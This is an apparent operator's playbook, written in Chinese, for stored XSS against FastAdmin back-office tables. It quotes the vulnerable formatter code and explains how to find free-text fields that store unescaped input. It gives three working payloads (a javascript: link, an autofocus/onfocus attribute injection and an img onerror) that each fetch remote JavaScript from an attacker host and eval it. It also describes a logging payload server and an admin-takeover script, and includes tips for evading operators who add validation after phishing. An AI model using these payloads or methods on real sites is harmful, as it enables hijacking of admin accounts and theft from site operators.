# 后台列表 XSS 投递（FastAdmin）

## 先读公开的后台 JS

`/assets/js/backend/**` 不需要登录。必看 `require-table.js` 的 `formatter`：

```js
// url：值被插入两处
url: function (value, row, index) {
    value = value == null || value.length === 0 ? '' : value.toString();
    return '<div class="input-group input-group-sm" style="width:250px;margin:0 auto;">'
         + '<input type="text" class="form-control input-sm" value="' + value + '">'
         + '<span class="input-group-btn input-group-sm"><a href="' + value
         + '" target="_blank" class="btn btn-default btn-sm"><i class="fa fa-link"></i></a></span></div>';
}

// image：注意 href 是 javascript:，不是图片地址
image: function (value, row, index) {
    value = value == null || value.length === 0 ? '' : value.toString();
    value = value ? value : '/assets/img/blank.gif';
    var classname = typeof this.classname !== 'undefined' ? this.classname : 'img-sm img-center';
    var url = Fast.api.cdnurl(value, true);
    url = url.match(/^(\/|data:image\\)/) ? url : url + Config.upload.thumbstyle;
    return '<a href="javascript:"><img class="' + classname + '" src="' + url + '" /></a>';
}
```

含义：

- `url` 列 = **双注入点**：`<input value="...">` 属性注入 + `<a href="...">`。值里的 `"` 不被转义。
- `image` 列 = `<img src="...">`：**SVG 在 `<img>` 里不执行脚本**，`<a href="javascript:">` 点击也无动作。别把「管理员会点开证件照」当投递假设，除非确认它会以文档方式打开 URL。
- 没有 formatter 的列（username/nickname/email/mobile 常见）由 bootstrap-table 默认渲染，通常按 HTML 插入 —— 但注册/资料接口往往 strip_tags 或格式校验，先测再信。

## 找可写的自由字段

优先找**不校验、不限长**的字段：反馈的 `site`、外链 URL、备注、留言标题。

判定方法：提交带 `"`、`<`、`javascript:` 的值，看接口是否 200、回显是否原样；被拒时读错误文案：

- 「请填写正确的姓名」/「请填写备注」= 有内容校验
- 「用户名不能为空」+ 提交的 HTML = 被 strip_tags 清空
- 原样 200 = 可写，继续

## 三种载荷形态（同一 payload 全投）

```
# 1) href 可点：javascript: 短加载器
javascript:fetch('//<EXFIL>/p').then(r=>r.text()).then(eval)

# 2) input 属性注入：零点击（autofocus 插入即聚焦）
x" autofocus onfocus="fetch('//<EXFIL>/p').then(r=>r.text()).then(eval)" y="

# 3) 默认 HTML 渲染：零点击
<img src=x onerror="fetch('//<EXFIL>/p').then(r=>r.text).then(eval)">
```

## 载荷服务器

`scripts/xss_payload_server.py`：`/p` 返回完整 JS（`application/javascript` + `Access-Control-Allow-Origin: *`），其余路径返回 1x1 GIF 并记录所有请求（path/UA/query/body）。

页面里的 `eval` 在目标源执行；完整载荷（`templates/admin_takeover_payload.js`）用相对路径打 `/master.php/*` 并自带 `X-Forwarded-For`。

## 服务端会变

运营者读到钓鱼消息后可能给提交接口加校验。同一条报文从成功变「信息有误」就是信号：立刻停用该投递面，改用已入库的旧载荷或多路并行，不要在已死的面上反复重试。
